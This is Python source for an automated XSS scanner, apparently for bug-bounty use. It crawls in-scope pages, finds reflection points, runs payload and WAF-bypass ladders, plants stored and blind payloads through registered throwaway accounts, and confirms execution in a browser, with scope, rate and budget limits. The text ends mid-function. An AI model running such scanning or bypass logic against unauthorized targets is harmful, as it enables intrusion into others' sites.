"""Deterministic XSS scanner lane (``lasr xss-scan``).

Give it seed URL(s); it crawls same-scope pages, discovers injection
points (query parameters, GET form fields, optionally hidden parameters
from a wordlist and a path-append point), probes each point for
reflection and classifies the reflection context, tries a deterministic
payload ladder per context embedding the ``xss_canary_js`` nonce, and
confirms execution in the real browser via ``BrowserTool`` ``xss_probe``.
A finding is confirmed only when the browser reports ``executed=true``
for the payload nonce AND a benign-value negative control on the same
point reports ``executed=false``. Reflected-but-unconfirmed points are
reported separately.

Phase 2 adds SPA route discovery (JS bundle mining plus rendered-browser
discovery) and a fragment/DOM injection lane confirmed the same way.
The DOM lane runs marker probes and confirmations in parallel across
tabs of the one shared Camoufox (--dom-tabs, default 4, clamp 1..8;
1 reproduces sequential behavior). Parallel tabs raise concurrent load
on the target: lower --dom-tabs for strict program rate rules.
Phase 3 adds POST form discovery with POST-reflected confirmation via
real browser form submission, plus an opt-in stored lane (--stored)
with identity separation: identity A plants, identity B (or a fresh
anonymous session) views, and execution must fire in the viewer
context. Planted content is reported with cleanup status. Katana seed expansion (--katana), Telegram/webhook confirmed alerts, and GUI report viewer (lasr xss-gui) are wired.
Phase 9 adds opt-in GraphQL stored (--graphql-stored), multipart
SVG/HTML upload (--upload), and AI payload fallback
(--ai-fallback, after tier-1+tier-2 fail, sanitized context only). Phase 6 adds an
opt-in blind XSS lane (--blind with --oob-url or --oob-listen):
callback payloads carry only a nonce plus document.domain,
location, title, and referrer, never cookies or tokens; a nonce
callback is the confirmation. Phase 7 adds a postMessage DOM
lane (on by default, browser-only, no planting): a null-origin
attacker harness iframes the target and posts payload shapes.
Phase 8 adds opt-in header/cookie injection (--headers). Phase 4 adds an
opt-in API/JSON stored lane (--api-stored): API endpoints are
discovered from bundle/network paths and OpenAPI documents, content
endpoints are classified, optional throwaway accounts A/B are
registered (--register creates accounts on the target), A plants via
JSON, and execution must fire in B's browser context. Phase 5 adds
an adaptive tier-2 sanitizer/WAF bypass ladder: when reflection or
render is proven but tier-1 payloads do not execute (or a WAF blocks
them), the filter is fingerprinted from what survived and mutation
variants conditioned on that profile are tried under a per-point cap
(--no-bypass disables, --max-bypass-attempts caps). No IP rotation
or header spoofing is used to evade bans.

Safety rails mirror the hunt engine: explicit host allowlist scope
checked on every URL including redirect hops, the identification header
on every HTTP request, a hard HTTP request budget, and a per-host rate
limit. Browser confirmation navigations are counted separately.
"""
from __future__ import annotations

import argparse
import bisect
import email.message
import http.server
import json
import os
import re
import secrets
import ssl
import sys
import threading
import time
import urllib.error
import urllib.request
from collections import deque
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from datetime import datetime, timezone
from html.parser import HTMLParser
from pathlib import Path
from typing import Any, Callable
from urllib.parse import parse_qsl, quote, urlencode, urljoin, urlsplit, urlunsplit

from .browser import xss_canary_js
from .identities import Identity, IdentityJar
from .network_guard import (GuardedHTTPHandler, GuardedHTTPSHandler,
                            NetworkGuard)
from .output import terminal_safe
from .proxy import ForcedProxyHandler
from .socks_proxy import (Socks5HTTPHandler, Socks5HTTPSHandler,
                          is_socks_proxy_url, normalize_socks_url,
                          parse_socks_url)
from .tls_fingerprint import (NetworkBlockedTransportError, TransportError,
                              is_available as tls_is_available,
                              normalize_impersonate, send_curl_cffi)
from .tools_base import HuntScope, parse_identify_header
from .traffic_replay import PersistentSessionStore, import_storage_state
from .url_policy import AmbiguousURLError, parse_strict_url
from .xss_ai import (XssAiClient, XssAiConfig, XssPointContext,
                     run_ai_fallback)
from .xss_alerts import (add_alert_arguments, alert_config_from_args,
                         send_confirmed_alerts)
from .xss_eval import (compare_evals, compare_exit_code, run_eval,
                       write_eval_reports)
from .xss_graphql import GraphQLLaneConfig, GraphQLXssLane
from .xss_graphql_ext import GraphQLExtConfig, GraphQLExtLane
from .xss_katana import (KatanaNotFoundError, add_katana_arguments,
                         katana_config_from_args, run_katana)
from .xss_oob import OobPollClient, OobPollConfig
from .xss_tui import TuiState, run_tui
from .xss_upload import UploadLaneConfig, UploadXssLane
from .xss_ux import expand_preset, summary_card

STATIC_EXTENSIONS = {
    ".css", ".js", ".mjs", ".png", ".jpg", ".jpeg", ".gif", ".svg",
    ".ico", ".webp", ".avif", ".woff", ".woff2", ".ttf", ".otf", ".eot",
    ".pdf", ".zip", ".gz", ".tar", ".mp3", ".mp4", ".webm", ".mov",
    ".xml", ".txt", ".map", ".json",
}

# Common parameter names for --hidden-params. Bounded on purpose: every
# name costs one probe request per probed page.
HIDDEN_PARAM_WORDLIST = (
    "q", "query", "search", "keyword", "term", "name", "id", "page",
    "debug", "test", "input", "value", "text", "title", "msg", "message",
    "error", "redirect", "url", "next", "return", "callback", "lang",
    "locale", "category", "cat", "type", "sort", "order", "filter",
    "email", "user", "username", "comment", "content", "desc",
    "description", "ref", "source", "campaign", "preview", "mode",
    "view", "format", "theme", "color", "size",
)

PROBE_CHARS = "\"'<>" + "`"
_ENCODED_FORMS = {
    "<": ("&lt;", "&#60;", "&#x3c;", "%3c"),
    ">": ("&gt;", "&#62;", "&#x3e;", "%3e"),
    '"': ("&quot;", "&#34;", "&#x22;", "%22"),
    "'": ("&#39;", "&apos;", "&#x27;", "%27"),
    "`": ("&#96;", "&#x60;", "%60"),
}

MAX_BODY_BYTES = 512_000
MAX_REDIRECTS = 5
DEFAULT_USER_AGENT = "LASR-xss-scan/1.0"


def _normalize_proxy_url(proxy_url: str | None) -> str:
    text = str(proxy_url or "").strip()
    if not text:
        return ""
    if text.lower() == "tor" or is_socks_proxy_url(text):
        normalized = normalize_socks_url(text)
        parse_socks_url(normalized)
        return normalized
    parsed = urlsplit(text)
    scheme = (parsed.scheme or "").lower()
    if scheme not in ("http", "https"):
        raise ValueError(
            f"unsupported proxy scheme {parsed.scheme!r}; "
            "expected http, https, socks5, socks5h, or tor")
    if not parsed.hostname:
        raise ValueError("proxy URL requires a hostname")
    return text


def _validate_user_agent(user_agent: str | None) -> str:
    text = str(user_agent or "").strip()
    if not text:
        return ""
    if any(ord(c) < 32 or ord(c) == 127 for c in text):
        raise ValueError("user_agent must not contain control characters")
    return text


class BudgetExhausted(RuntimeError):
    pass


class FetchError(RuntimeError):
    pass


@dataclass
class XssScanConfig:
    seeds: list[str]
    scope_hosts: list[str] = field(default_factory=list)
    max_pages: int = 50
    max_requests: int = 500
    rate: float = 5.0  # requests per second per host; <=0 means unlimited
    depth: int = 3
    out_dir: Path = Path("lasr-xss-scan-out")
    hidden_params: bool = False
    hidden_max_pages: int = 3
    path_append: bool = False
    browser: bool = True
    dom_lane: bool = True
    max_bundles: int = 6
    max_bundle_bytes: int = 2_000_000
    max_routes: int = 80
    max_dom_points: int = 120
    dom_wait_ms: int = 2500
    # Parallel DOM-lane tabs in the one shared Camoufox. Clamped to the
    # browser tab cap; 1 reproduces sequential behavior. More tabs mean
    # more concurrent load on the target.
    dom_tabs: int = 4
    # Phase 3. POST-reflected probing submits forms (it can create
    # records on stored backends), so --no-post turns it off; login,
    # delete, password, and payment forms are always skipped. Stored
    # planting is opt-in only.
    post_forms: bool = True
    stored: bool = False
    max_stored_plants: int = 20
    # Identity specs: cookie string ("a=b; c=d"), header line(s)
    # ("Authorization: Bearer ..."), or a path to a header file.
    # Values are credentials: never printed or written to reports.
    identity_a: str = ""
    identity_b: str = ""
    # Phase 4. API/JSON stored planting is opt-in; --register creates
    # two throwaway accounts on the target (credentials stay in
    # memory, labels A/B only in reports). --api-config is a JSON file
    # with operator endpoint/field/auth mapping (assisted mode).
    api_stored: bool = False
    register: bool = False
    api_config: str = ""
    max_api_endpoints: int = 12
    # Render discovery for one API field: every discovered route is a
    # candidate for viewer B, ranked by content keywords and checked
    # in that order up to this cap. Interactions (search/filter plus
    # pagination/load-more clicks) are capped per route and replayed
    # for payload confirmation and the negative control.
    max_api_render_routes: int = 24
    max_api_render_interactions: int = 12
    # Phase 5. Tier-2 bypass variants run only after tier-1 fails on
    # a proven reflection/render (or WAF block), capped per point.
    bypass: bool = True
    max_bypass_attempts: int = 24
    # Phase 6. Blind planting is opt-in and needs an operator OOB
    # callback base or a local listener port.
    blind: bool = False
    oob_url: str = ""
    oob_listen: int = 0
    # External OOB: JSON callback-log poll URL. Empty defaults to
    # <oob_url>/__lasr/callbacks (see xss_oob operator contract).
    oob_poll_url: str = ""
    oob_poll_interval: float = 2.0
    blind_wait: float = 30.0
    max_blind_plants: int = 20
    # Phase 7. postMessage probing is browser-only and plants
    # nothing, so it defaults on when the browser is enabled.
    postmessage: bool = True
    max_postmessage_points: int = 12
    # Phase 8. Header/cookie probing costs extra requests per page
    # and can land in server logs, so it is opt-in.
    headers: bool = False
    max_header_points: int = 40
    # Phase 9. GraphQL mutations and file uploads plant persistent
    # content, so both lanes are opt-in. AI fallback sends sanitized
    # context to the configured LLM provider, also opt-in.
    graphql_stored: bool = False
    graphql_endpoints: list[str] = field(default_factory=list)
    max_graphql_mutations: int = 12
    upload: bool = False
    max_upload_plants: int = 20
    max_upload_attempts: int = 12
    ai_fallback: bool = False
    ai_max_calls: int = 2
    ai_max_attempts: int = 12

    def __post_init__(self) -> None:
        self.dom_tabs = max(1, min(8, int(self.dom_tabs)))
        self.max_stored_plants = max(0, int(self.max_stored_plants))
        self.max_bypass_attempts = max(0, int(self.max_bypass_attempts))
        self.max_blind_plants = max(0, int(self.max_blind_plants))
        self.max_postmessage_points = max(
            0, int(self.max_postmessage_points))
        self.max_header_points = max(0, int(self.max_header_points))
        self.max_graphql_mutations = max(
            0, int(self.max_graphql_mutations))
        self.max_upload_plants = max(0, int(self.max_upload_plants))
        self.max_upload_attempts = max(0, int(self.max_upload_attempts))
        self.ai_max_calls = max(0, int(self.ai_max_calls))
        self.ai_max_attempts = max(0, int(self.ai_max_attempts))
        self.max_api_render_routes = max(
            0, min(64, int(self.max_api_render_routes)))
        self.max_api_render_interactions = max(
            0, min(30, int(self.max_api_render_interactions)))
        self.blind_wait = max(0.0, float(self.blind_wait))
        self.oob_poll_interval = max(0.05, float(self.oob_poll_interval))
        if self.blind and not (self.oob_url or self.oob_listen):
            raise ValueError(
                "--blind requires --oob-url <base> or "
                "--oob-listen <port>")
        self.proxy_url = _normalize_proxy_url(self.proxy_url)
        self.tls_impersonate = normalize_impersonate(self.tls_impersonate) or ""
        self.user_agent = _validate_user_agent(self.user_agent)
    progress_callback: Any = None
    identify: tuple[str, str] = ("X-Bug-Bounty", "Ini-Amin")
    timeout: float = 10.0
    max_payloads_per_point: int = 8
    proxy_url: str = ""
    tls_impersonate: str = ""
    user_agent: str = ""

    def scope(self) -> HuntScope:
        hosts = list(self.scope_hosts)
        if not hosts:
            hosts = [urlsplit(seed).hostname or "" for seed in self.seeds]
        return HuntScope.build(scope=hosts)


@dataclass
class FetchResult:
    url: str
    status: int
    body: str
    content_type: str
    final_url: str
    headers: dict[str, str] = field(default_factory=dict)


@dataclass
class InjectionPoint:
    url: str  # base URL without the injected value applied
    param: str
    location: str  # query | form | hidden | path
    base_params: list[tuple[str, str]] = field(default_factory=list)

    @property
    def template(self) -> str:
        parts = urlsplit(self.url)
        return urlunsplit((parts.scheme, parts.netloc, parts.path, "", ""))

    @property
    def key(self) -> tuple[str, str, str]:
        return (self.template, self.param, self.location)

    def build_url(self, value: str) -> str:
        parts = urlsplit(self.url)
        if self.location == "path":
            path = parts.path.rstrip("/") + "/" + quote(value, safe="")
            return urlunsplit((parts.scheme, parts.netloc, path,
                               parts.query, ""))
        params = [(k, v) for k, v in self.base_params if k != self.param]
        params.append((self.param, value))
        return urlunsplit((parts.scheme, parts.netloc, parts.path,
                           urlencode(params), ""))


def _fold_cookie_header(value: str, cookies: dict[str, str]) -> None:
    for pair in value.split(";"):
        if "=" in pair:
            cname, cvalue = pair.split("=", 1)
            if cname.strip():
                cookies[cname.strip()] = cvalue.strip()


def _identity_from_profile_dict(prof: dict[str, Any], name: str) -> Identity:
    headers: dict[str, str] = {}
    cookies: dict[str, str] = {}
    raw_headers = prof.get("headers")
    if isinstance(raw_headers, dict):
        for key, value in raw_headers.items():
            k = str(key).strip()
            v = str(value).strip()
            if not k:
                continue
            if k.lower() == "cookie":
                _fold_cookie_header(v, cookies)
            else:
                headers[k] = v
    raw_cookies = prof.get("cookies")
    if isinstance(raw_cookies, list):
        for item in raw_cookies:
            if isinstance(item, dict) and item.get("name"):
                cname = str(item["name"]).strip()
                if cname:
                    cookies[cname] = str(item.get("value") or "")
    elif isinstance(raw_cookies, dict):
        for cname, cvalue in raw_cookies.items():
            clean_name = str(cname).strip()
            if clean_name:
                cookies[clean_name] = str(cvalue)
    return Identity(name=name, headers=headers, cookies=cookies)


def _extract_identity_local_storage(spec: str) -> dict[str, dict[str, str]]:
    """Extract per-origin localStorage pairs from a Playwright storageState file.

    Values stay strictly in memory for same-origin browser seeding and are
    never logged or written to reports.
    """
    text = (spec or "").strip()
    if not text or not os.path.isfile(text):
        return {}
    try:
        raw = Path(text).read_text(encoding="utf-8").strip()
        if not raw.startswith("{"):
            return {}
        parsed = json.loads(raw)
    except (OSError, ValueError):
        return {}
    if not isinstance(parsed, dict) or not isinstance(parsed.get("origins"), list):
        return {}
    out: dict[str, dict[str, str]] = {}
    for entry in parsed["origins"]:
        if not isinstance(entry, dict):
            continue
        origin = str(entry.get("origin") or "").strip()
        parts = urlsplit(origin)
        if not (parts.scheme and parts.netloc):
            continue
        origin_key = f"{parts.scheme.lower()}://{parts.netloc.lower()}"
        items = entry.get("localStorage")
        if not isinstance(items, list):
            continue
        bucket = out.setdefault(origin_key, {})
        for item in items:
            if isinstance(item, dict) and item.get("name"):
                bucket[str(item["name"])] = str(item.get("value") or "")
    return {k: v for k, v in out.items() if v}


def parse_identity_spec(spec: str, name: str) -> Identity:
    """Parse an identity spec into an Identity without echoing secrets.

    Accepted shapes:
    - a cookie string (``a=b; c=d``)
    - one or more header lines (``Authorization: Bearer ...``)
    - a path to a header/cookie file
    - a Playwright ``storageState.json`` file (cookies + derived Bearer auth)
    - a LASR ``PersistentSessionStore`` reference (``<sessions.json>:<actor>``
      or a single-profile store file)

    A ``Cookie:`` header line is folded into the cookie dict so browser
    seeding works.
    """
    text = (spec or "").strip()
    if not text:
        return Identity(name=name)
    if ":" in text and "\n" not in text and not os.path.isfile(text):
        raw_path, _sep, actor = text.rpartition(":")
        actor_name = actor.strip()
        if raw_path and actor_name and os.path.isfile(raw_path):
            store = PersistentSessionStore(raw_path)
            prof = store.get_profile(actor_name)
            if prof is None:
                available = [p["name"] for p in store.list_profiles()]
                suffix = (f" (available: {', '.join(available)})"
                          if available else "")
                raise ValueError(
                    f"unknown session profile {actor_name!r} in "
                    f"{raw_path}{suffix}")
            return _identity_from_profile_dict(prof, name)
    if os.path.isfile(text):
        file_text = Path(text).read_text(encoding="utf-8").strip()
        if file_text.startswith("{"):
            try:
                parsed_obj = json.loads(file_text)
            except ValueError:
                parsed_obj = None
            if isinstance(parsed_obj, dict):
                if isinstance(parsed_obj.get("origins"), list) or (
                    isinstance(parsed_obj.get("cookies"), list)
                    and "headers" not in parsed_obj
                ):
                    imported = import_storage_state(parsed_obj, label=name)
                    merged_headers = dict(imported.get("headers") or {})
                    if isinstance(parsed_obj.get("headers"), dict):
                        for hk, hv in parsed_obj["headers"].items():
                            merged_headers[str(hk)] = str(hv)
                    return _identity_from_profile_dict(
                        {"headers": merged_headers,
                         "cookies": imported.get("cookies") or []},
                        name)
                if "headers" in parsed_obj or "cookies" in parsed_obj:
                    return _identity_from_profile_dict(parsed_obj, name)
                if parsed_obj and all(
                    isinstance(v, dict)
                    and ("headers" in v or "cookies" in v)
                    for v in parsed_obj.values()
                ):
                    if len(parsed_obj) == 1:
                        only_prof = next(iter(parsed_obj.values()))
                        return _identity_from_profile_dict(only_prof, name)
                    names = ", ".join(sorted(str(k) for k in parsed_obj))
                    raise ValueError(
                        f"session store {text} contains multiple profiles "
                        f"({names}); specify '{text}:<profile>'")
        text = file_text
    headers: dict[str, str] = {}
    cookies: dict[str, str] = {}
    if not text:
        return Identity(name=name)
    lines = [line.strip() for line in text.splitlines() if line.strip()]
    header_lines = [line for line in lines
                    if re.match(r"^[A-Za-z][A-Za-z0-9-]*\s*:", line)
                    and "=" not in line.split(":", 1)[0]]
    if header_lines and len(header_lines) == len(lines):
        for line in lines:
            key, value = line.split(":", 1)
            key, value = key.strip(), value.strip()
            if key.lower() == "cookie":
                _fold_cookie_header(value, cookies)
            else:
                headers[key] = value
    else:
        _fold_cookie_header(text.replace("\n", ";"), cookies)
    return Identity(name=name, headers=headers, cookies=cookies)


@dataclass
class PostForm:
    page_url: str
    action: str
    fields: list[tuple[str, str, str]]  # (name, value, type)
    enctype: str = "application/x-www-form-urlencoded"
    source: str = "static"  # static | rendered

    @property
    def key(self) -> tuple[str, str, tuple[str, ...]]:
        return (self.page_url, self.action,
                tuple(name for name, _v, _t in self.fields))

    def injectable_fields(self) -> list[str]:
        names: list[str] = []
        for name, _value, ftype in self.fields:
            lowered = name.lower()
            if ftype in ("hidden", "password", "file", "submit",
                         "button", "checkbox", "radio", "image",
                         "reset"):
                continue
            if any(token in lowered for token in
                   ("csrf", "token", "password", "passwd", "otp",
                    "captcha")):
                continue
            if name not in names:
                names.append(name)
        return names

    def build_fields(self, field: str, value: str) -> list[tuple[str, str]]:
        """All fields with ``field`` replaced; hidden/CSRF preserved.

        Empty sibling text fields get benign filler so required-field
        validation does not reject the submission before reflection.
        """
        out: list[tuple[str, str]] = []
        replaced = False
        for name, current, ftype in self.fields:
            if name == field and not replaced:
                out.append((name, value))
                replaced = True
            elif current:
                out.append((name, current))
            elif ftype == "email" or "email" in name.lower():
                out.append((name, "lasr-test@example.com"))
            elif ftype in ("text", "search", "url", "tel", "textarea",
                           ""):
                out.append((name, "lasrtest"))
            else:
                out.append((name, current))
        if not replaced:
            out.append((field, value))
        return out


def _safe_urljoin(base: str, ref: str) -> str:
    """urljoin that tolerates malformed target-supplied references."""
    try:
        return urljoin(base, ref)
    except (ValueError, TypeError):
        return ""


def normalize_url(url: str) -> str | None:
    """Canonical form for crawl dedup; None when unusable or static."""
    try:
        parsed = parse_strict_url(url)
    except AmbiguousURLError:
        return None
    path = parsed.path or "/"
    lowered = path.lower()
    if any(lowered.endswith(ext) for ext in STATIC_EXTENSIONS):
        return None
    netloc = parsed.host
    if parsed.port and not ((parsed.scheme == "http" and parsed.port == 80)
                            or (parsed.scheme == "https"
                                and parsed.port == 443)):
        netloc = f"{parsed.host}:{parsed.port}"
    if ":" in parsed.host:  # IPv6 literal
        netloc = f"[{parsed.host}]" + (
            f":{parsed.port}" if parsed.port else "")
    query_pairs = sorted(parse_qsl(parsed.query, keep_blank_values=True))
    return urlunsplit((parsed.scheme, netloc, path,
                       urlencode(query_pairs), ""))


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def parse_retry_after(value: str | None) -> float | None:
    """Retry-After seconds (delta or HTTP-date), capped at 60s."""
    if not value:
        return None
    text = str(value).strip()
    try:
        return max(0.0, min(60.0, float(text)))
    except ValueError:
        pass
    try:
        from email.utils import parsedate_to_datetime
        when = parsedate_to_datetime(text)
        if when is None:
            return None
        if when.tzinfo is None:
            when = when.replace(tzinfo=timezone.utc)
        delta = (when - datetime.now(timezone.utc)).total_seconds()
        return max(0.0, min(60.0, delta))
    except Exception:
        return None


class HttpFetcher:
    """Scope-checked, rate-limited, budget-counted GET/POST fetcher.

    Identity requests reuse the operator IdentityJar cookie jars, so
    session cookies set by the target persist per identity. Identity
    header/cookie values are credentials and are never logged here.
    """

    def __init__(self, *, scope: HuntScope,
                 identify: tuple[str, str] = ("X-Bug-Bounty", "Ini-Amin"),
                 rate: float = 5.0, max_requests: int = 500,
                 timeout: float = 10.0,
                 identities: IdentityJar | None = None,
                 network_guard: NetworkGuard | None = None,
                 proxy_url: str = "",
                 tls_impersonate: str = "",
                 user_agent: str = ""):
        self.scope = scope
        self.network_guard = (
            network_guard if network_guard is not None else NetworkGuard())
        self.identify = identify
        self.rate = rate
        self.max_requests = max_requests
        self.timeout = timeout
        self.identities = identities
        self.proxy_url = _normalize_proxy_url(proxy_url)
        self.user_agent = _validate_user_agent(user_agent)
        self.tls_impersonate_requested = (
            normalize_impersonate(tls_impersonate) or "")
        self.tls_impersonate: str | None = (
            self.tls_impersonate_requested
            if (self.tls_impersonate_requested and tls_is_available())
            else None
        )
        self.tls_fallback: str | None = (
            "curl_cffi_not_installed"
            if (self.tls_impersonate_requested and self.tls_impersonate is None)
            else None
        )
        self.requests = 0
        self._last_by_host: dict[str, float] = {}
        self._cooldown_until: dict[str, float] = {}
        opener_handlers: list[Any] = [_NoRedirect()]
        if self.proxy_url:
            if is_socks_proxy_url(self.proxy_url):
                opener_handlers.extend([
                    urllib.request.ProxyHandler({}),
                    Socks5HTTPHandler(self.proxy_url),
                    Socks5HTTPSHandler(
                        self.proxy_url,
                        context=ssl.create_default_context()),
                ])
            else:
                opener_handlers.extend([
                    ForcedProxyHandler(self.proxy_url),
                    urllib.request.HTTPSHandler(
                        context=ssl.create_default_context()),
                ])
        else:
            opener_handlers.extend([
                urllib.request.HTTPSHandler(
                    context=ssl.create_default_context()),
                urllib.request.ProxyHandler({}),
                GuardedHTTPHandler(self.network_guard, scope),
                GuardedHTTPSHandler(self.network_guard, scope),
            ])
        self._opener = urllib.request.build_opener(*opener_handlers)

    def _pace(self, host: str) -> None:
        # Retry-After cooldown applies even when rate pacing is off:
        # a 429/403 with Retry-After is the target asking for a pause.
        now = time.monotonic()
        cooldown = self._cooldown_until.get(host, 0.0) - now
        if cooldown > 0:
            time.sleep(cooldown)
        if self.rate <= 0:
            return
        interval = 1.0 / self.rate
        now = time.monotonic()
        wait = self._last_by_host.get(host, 0.0) + interval - now
        if wait > 0:
            time.sleep(wait)
        self._last_by_host[host] = time.monotonic()

    def _note_retry_after(self, host: str, status: int,
                          headers: Any) -> None:
        if status not in (403, 406, 429) or not headers:
            return
        delay = parse_retry_after(headers.get("Retry-After"))
        if delay is not None:
            self._cooldown_until[host] = time.monotonic() + delay

    def fetch(self, url: str, max_bytes: int = MAX_BODY_BYTES,
              identity: str | None = None,
              extra_headers: dict[str, str] | None = None,
              extra_cookies: dict[str, str] | None = None
              ) -> FetchResult:
        return self._request("GET", url, None, max_bytes, identity,
                             extra_headers=extra_headers,
                             extra_cookies=extra_cookies)

    def post(self, url: str, data: list[tuple[str, str]],
             max_bytes: int = MAX_BODY_BYTES,
             identity: str | None = None) -> FetchResult:
        """Urlencoded POST; counts against the same request budget."""
        return self._request("POST", url, data, max_bytes, identity)

    def post_multipart(self, url: str, body: bytes, content_type: str,
                       max_bytes: int = MAX_BODY_BYTES,
                       identity: str | None = None) -> FetchResult:
        """Raw multipart POST; same scope/identify/rate/budget rails."""
        return self._request("POST", url, None, max_bytes, identity,
                             raw_body=body,
                             raw_content_type=content_type)

    def request_json(self, method: str, url: str,
                     payload: Any = None,
                     max_bytes: int = MAX_BODY_BYTES,
                     identity: str | None = None) -> FetchResult:
        """JSON API request (GET/POST/PUT/PATCH/DELETE), same rails:
        scope on every hop, identification header, rate, budget."""
        return self._request(method.upper(), url, None, max_bytes,
                             identity, json_payload=payload)

    def _request(self, method: str, url: str,
                 data: list[tuple[str, str]] | None,
                 max_bytes: int, identity: str | None,
                 json_payload: Any = None,
                 raw_body: bytes | None = None,
                 raw_content_type: str = "",
                 extra_headers: dict[str, str] | None = None,
                 extra_cookies: dict[str, str] | None = None
                 ) -> FetchResult:
        current = url
        current_method = method
        current_data = data
        current_json = json_payload
        current_raw = raw_body
        for _hop in range(MAX_REDIRECTS + 1):
            try:
                parsed = parse_strict_url(current)
            except AmbiguousURLError as exc:
                raise FetchError(f"ambiguous_url: {exc}") from exc
            if not self.scope.allows(parsed.host):
                raise FetchError(f"out_of_scope: {parsed.host}")
            port = parsed.port or (
                443 if parsed.scheme == "https" else 80)
            allowed, reason = self.network_guard.check(
                parsed.host, port, scope=self.scope)
            if not allowed:
                raise FetchError(f"{reason}: {parsed.host}")
            if self.requests >= self.max_requests:
                raise BudgetExhausted(
                    f"request budget {self.max_requests} exhausted")
            self._pace(parsed.host)
            self.requests += 1
            headers = {
                self.identify[0]: self.identify[1],
                "Accept": "text/html,application/xhtml+xml,*/*;q=0.5",
            }
            if self.user_agent:
                headers["User-Agent"] = self.user_agent
            elif self.tls_impersonate is None:
                headers["User-Agent"] = DEFAULT_USER_AGENT
            body_bytes = None
            if current_raw is not None:
                body_bytes = current_raw
                headers["Content-Type"] = raw_content_type
            elif current_json is not None:
                body_bytes = json.dumps(current_json).encode()
                headers["Content-Type"] = "application/json"
                headers["Accept"] = "application/json"
            elif current_method == "POST":
                body_bytes = urlencode(current_data or []).encode()
                headers["Content-Type"] = \
                    "application/x-www-form-urlencoded"
            ident = None
            if identity and self.identities is not None:
                ident = self.identities.get(identity)
                if ident is not None:
                    for key, value in ident.headers.items():
                        if key.lower() != "cookie":
                            headers[key] = value
                    self.identities.seed_cookies(identity, current)
            for key, value in (extra_headers or {}).items():
                headers[key] = value
            if extra_cookies:
                probe = "; ".join(f"{k}={v}" for k, v in
                                  extra_cookies.items())
                existing = headers.get("Cookie")
                headers["Cookie"] = (existing + "; " + probe) \
                    if existing else probe
            jar = (
                self.identities.jar_for(identity)
                if (ident is not None and identity is not None
                    and self.identities is not None)
                else None
            )
            if self.tls_impersonate is not None:
                try:
                    cffi_res = send_curl_cffi(
                        method=current_method,
                        url=current,
                        headers=headers,
                        body=body_bytes,
                        timeout=self.timeout,
                        max_bytes=max_bytes,
                        follow_redirects=False,
                        profile=self.tls_impersonate,
                        proxy_url=self.proxy_url or None,
                        cookie_jar=jar,
                        host_allowed=self.scope.allows,
                        network_guard=self.network_guard,
                        scope=self.scope,
                    )
                except (NetworkBlockedTransportError, TransportError) as exc:
                    raise FetchError(str(exc)) from exc
                status = int(cffi_res["status"])
                msg = email.message.Message()
                for hk, hv in (cffi_res.get("headers") or {}).items():
                    msg[str(hk)] = str(hv)
                resp_headers: Any = msg
                raw = bytes(cffi_res.get("body") or b"")
            else:
                request = urllib.request.Request(
                    current, data=body_bytes, method=current_method,
                    headers=headers)
                if jar is not None:
                    jar.add_cookie_header(request)
                try:
                    with self._opener.open(request,
                                           timeout=self.timeout) as response:
                        status = response.status
                        resp_headers = response.headers
                        raw = response.read(max_bytes)
                        if jar is not None:
                            try:
                                jar.extract_cookies(response, request)
                            except Exception:
                                pass
                except urllib.error.HTTPError as exc:
                    status = exc.code
                    resp_headers = exc.headers
                    raw = exc.read(max_bytes) if exc.fp else b""
                    if jar is not None:
                        try:
                            jar.extract_cookies(exc, request)  # type: ignore[arg-type]
                        except Exception:
                            pass
                except (urllib.error.URLError, TimeoutError, OSError) as exc:
                    raise FetchError(f"{type(exc).__name__}: {exc}") from exc
            self._note_retry_after(parsed.host, status, resp_headers)
            location = resp_headers.get("Location") if resp_headers else None
            if status in (301, 302, 303, 307, 308) and location:
                joined_location = _safe_urljoin(current, location)
                if not joined_location:
                    raise FetchError("invalid_redirect_url")
                current = joined_location
                if status in (301, 302, 303):
                    current_method = "GET"
                    current_data = None
                    current_json = None
                    current_raw = None
                continue
            content_type = (resp_headers.get_content_type()
                            if resp_headers else "text/html")
            charset = (resp_headers.get_content_charset()
                       if resp_headers else None) or "utf-8"
            try:
                body = raw.decode(charset, errors="replace")
            except (LookupError, UnicodeError):
                body = raw.decode("utf-8", errors="replace")
            return FetchResult(
                url=url, status=status, body=body,
                content_type=content_type, final_url=current,
                headers={k.lower(): v for k, v in
                         (resp_headers.items() if resp_headers else [])})
        raise FetchError("too_many_redirects")


class _PageParser(HTMLParser):
    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.links: list[str] = []
        self.scripts: list[str] = []
        self.forms: list[dict[str, Any]] = []
        self._form: dict[str, Any] | None = None

    def handle_starttag(self, tag, attrs):
        attr = dict(attrs)
        if tag == "a" and attr.get("href"):
            self.links.append(attr["href"])
        elif tag == "script" and attr.get("src"):
            self.scripts.append(attr["src"])
        elif tag == "form":
            self._form = {
                "action": attr.get("action") or "",
                "method": (attr.get("method") or "get").lower(),
                "enctype": (attr.get("enctype")
                            or "application/x-www-form-urlencoded").lower(),
                "fields": [],
                "field_types": [],
            }
        elif tag in ("input", "textarea", "select") and self._form is not None:
            name = attr.get("name")
            if name:
                self._form["fields"].append(
                    (name, attr.get("value") or ""))
                self._form["field_types"].append(
                    (attr.get("type") or tag).lower()
                    if tag == "input" else tag)

    def handle_endtag(self, tag):
        if tag == "form" and self._form is not None:
            self.forms.append(self._form)
            self._form = None


# --------------------------------------------------------------------------
# Reflection context classification
# --------------------------------------------------------------------------

_RAWTEXT_TAGS = {"script", "style", "textarea", "title"}
_TAG_OPEN_RE = re.compile(r"<(/?)([A-Za-z][A-Za-z0-9-]*)")


def _tag_subcontext(tag_text: str) -> str:
    """Context of a marker inside a tag, given tag text before the marker."""
    quote_char: str | None = None
    last_equals = -1
    i = 0
    while i < len(tag_text):
        char = tag_text[i]
        if quote_char:
            if char == quote_char:
                quote_char = None
        elif char in "\"'":
            quote_char = char
        elif char == "=":
            last_equals = i
        i += 1
    if quote_char == '"':
        return "attr-dq"
    if quote_char == "'":
        return "attr-sq"
    if last_equals >= 0:
        after = tag_text[last_equals + 1:]
        stripped = after.strip()
        # Marker right after '=' (or continuing an unquoted value with no
        # intervening space) sits in an unquoted attribute value.
        if not stripped or (" " not in stripped
                            and not after[-1].isspace()):
            return "attr-unquoted"
    return "unknown"


def classify_context(body: str, index: int) -> str:
    """Classify where ``body[index]`` sits: html, attr-dq, attr-sq,
    attr-unquoted, script, style, textarea, title, comment, or unknown."""
    pos = 0
    while pos < index:
        lt = body.find("<", pos, index)
